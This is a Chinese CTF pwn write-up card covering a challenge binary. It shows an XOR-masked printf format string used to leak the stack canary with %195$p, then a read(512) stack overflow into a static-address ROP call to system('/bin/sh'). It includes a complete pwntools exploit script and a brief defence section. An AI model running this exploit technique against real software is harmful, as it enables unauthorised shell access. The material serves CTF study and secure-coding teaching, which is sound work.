---
id: ctf-pwn-xor-hashed-format-string-canary-leak-static-stack-overflow-rop
title: XOR 洗过的可控 printf 格式串 + read(512) 栈溢出：按已知文件哈希反算 %195$p 泄 canary，静态链接 ROP system("/bin/sh")
type: scenario
domain: ctf
path: ctf/pwn
technique: xor-known-hash-format-string-canary-leak-static-rop
tags:
- pwn
- ctf
- stack
- format-string
- canary-leak
- xor
- static-binary
- rop
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1349
  verified_at: '2026-12-17T07:28:17+08:00'
  notes: 已对照原文与反编译代码核对：addinfo 三次 read(0,buf,512) 写入 v10[32]/v12[128]/v13[256]、v13 距 canary 0x100、sign 的 v15[k]=v13[k%len]^v14[k] 后 printf(v15)、静态地址 system 0x8052CF0 与 /bin/sh 0x080C7B8C、%195$p 与文件哈希异或反解，均与原文一致；已把哈希标签由 md5(a) 更正为 md5(a\n)（60b725f10c9c85c70d97880dfe8191b3 经 hashlib 验证等于 md5(a\n)，sendlineafter 发送带换行）；无 CVE，未设 affected_versions。
url: /docs/ctf/pwn/ctf-pwn-xor-hashed-format-string-canary-leak-static-stack-overflow-rop/
draft: false
kb_aliases:
- XOR 编码格式字符串
- 文件哈希异或签名名 printf
- 静态链接 canary 泄露 ROP
- '%195$p 泄 canary'
- 签名功能格式化字符串
---

## 一句话结论

静态链接“文件系统”程序的 sign 功能把用户输入的 16 字节签名者名字与文件哈希逐字节异或后直接 `printf(v15)`：上传一个内容已知的文件拿到其固定 16 字节哈希，把目标格式串（`%195$p`）与哈希异或回去即可让 printf 收到想要的格式串并泄露栈上 canary；随后 addinfo 用 `read(0, v13, 512)` 读入 256 字节缓冲区造成栈溢出，带 canary 覆盖返回地址，直接用静态二进制内的 `system` 与 `/bin/sh` 地址打 ROP。

## 原理

- **被 XOR 的格式串**：`sign()` 读入文件内容到 `v19`、`scanf("%16s")` 读签名者名字 `v13`；对文件算 16 字节哈希 `v14`，再 `v15[k] = v13[k % len] ^ v14[k]`（k=0..15），最后 `printf(v15)`。输出内容虽被异或，但异或的另一半是**确定性**的文件哈希：上传内容 `a` 得到哈希 `60b725f10c9c85c70d97880dfe8191b3`（md5("a\n")，sendlineafter 发送 "a" 自带换行；原文 exp 直接用该值）。
- **如何得到想要的格式串**：令 `v13[i] = 目标格式串[i] ^ hash[i]`（i 小于格式串长度），则 `v15` 前若干字节恰为目标格式串；原文 payload 为 `"%195$p\x00"`（7 字节，含 NUL 截断），逐字节异或哈希前 7 字节后作为签名名发送，printf 即按 `%195$p` 泄露第 195 个参数（canary）。
- **栈溢出**：`addinfo()` 三次 `read(0, buf, 512)` 分别写入 `v10[32]`、`v12[128]`、`v13[256]`，都远小于 512；第三次读 `v13` 时 `v13` 距 canary 仅 0x100 字节，写 `"a"*0x100 + canary + ...` 即可覆盖返回地址。
- **静态链接无需 libc 泄露**：二进制静态链接且 No PIE，`system`（0x8052CF0）与 `"/bin/sh"` 字符串（0x080C7B8C）地址固定，拿到 canary 后直接 `system("/bin/sh")` ROP。
- **其他**：文件名校验过滤 `/` 和 `.`，堵死目录穿越读文件；`sign()` 里 `printf("filedata: %s\n")` 缺参数是另一个信息点但非主链。

## 触发条件

- 程序把用户输入与确定性哈希/常量异或后再作为 printf 格式串（异或可被已知量反解）。
- 存在可覆盖 canary 与返回地址的栈溢出（read 长度大于缓冲区），且溢出可在线性读入后触发。
- 二进制静态链接或 No PIE，使 ROP 目标地址固定无需泄露。

## 利用步骤

1. 上传一个内容已知的文件（原文用文件名 `aa`、内容 `a`），本地算其哈希（md5("a\n") = `60b725f10c9c85c70d97880dfe8191b3`，sendlineafter 发送的 "a" 含换行）并转成 16 字节 raw。
2. 选 sign 功能：发送 filename=该文件、signer name = `bytes([ord(c) ^ hash[i] for i in range(7)])`（目标格式串 `%195$p\x00` 与哈希异或），从 `File sign: ` 后读出的 16 进制值即 canary。
3. 选 addinfo 功能：依次填 owner/date，最后一次 `read(0, v13, 512)` 发送 `b"a"*0x100 + p32(canary) + p32(0)*3 + p32(system) + p32(0) + p32(sh)`。
4. 返回时 ROP 跳到 `system("/bin/sh")` 拿 shell。

## PoC

```python
from pwn import *
code = ELF("./storage", checksec=False)
con = process("./storage")

con.sendlineafter("Login: ", "admin")
con.sendlineafter("Password: ", "admin")

# 1) 上传内容为 sendlineafter 发送的 "a\n"（哈希 md5("a\n") 已知）
con.sendlineafter("> ", "2")
con.sendlineafter("filename: ", "aa")
con.sendlineafter("data: ", "a")

filehash = bytes.fromhex("60b725f10c9c85c70d97880dfe8191b3")

# 2) sign：把 "%195$p\x00" 与文件哈希异或后再发送
payload = b"%195$p\x00"
signname = bytes(payload[i] ^ filehash[i] for i in range(len(payload)))
con.sendlineafter("> ", "4")
con.sendlineafter("filename: ", "aa")
con.sendlineafter("name: ", signname)
con.recvuntil("File sign: ")
canary = int(con.recvline().strip(), 16)

# 3) addinfo 栈溢出，带 canary 覆盖返回地址
con.sendlineafter("> ", "5")
con.sendlineafter("filename: ", "aa")
con.sendlineafter("name: ", "aa")
con.sendlineafter("date: ", "aa")
system = 0x8052CF0
sh = 0x080C7B8C
con.sendlineafter("name: ", b"a" * 0x100 + p32(canary) + p32(0) * 3 + p32(system) + p32(0) + p32(sh))

con.interactive()
```

## 变体与关联

- 变体：异或/加减/RC4 等可逆变换“编码”过的格式串，只要变换另一侧已知或可推导，都能反解回任意格式串。
- 关联：canary 泄露后 ROP 通用卡见 [[binary-pwn-format-string-canary-libc-leak-rop-system]]、[[binary-pwn-format-string-canary-leak-ret2copy-authorized-keys]]；静态链接直接 ROP 见 [[ctf-pwn-static-xor66-encrypted-ropchain-execve-syscall]]。
- 关联：同篇另一条 `buf[read()]=0` 的 off-by-null 卡见 [[ctf-pwn-read-return-index-offbynull-auth-flag-bypass]]。

## 检测与防御

- 任何经简单变换（XOR/加减）后的数据都不能当格式串：`printf("%s", v15)` 输出。
- `read` 长度用 `sizeof(buf)` 或更小，并检查返回值；开启栈保护与 PIE/ASLR 增加 hashed-format-string 的可利用门槛。
- 不要把“哈希 + 用户输入异或”的缓冲当作可信输出通道，即便字节看似被“加密”。
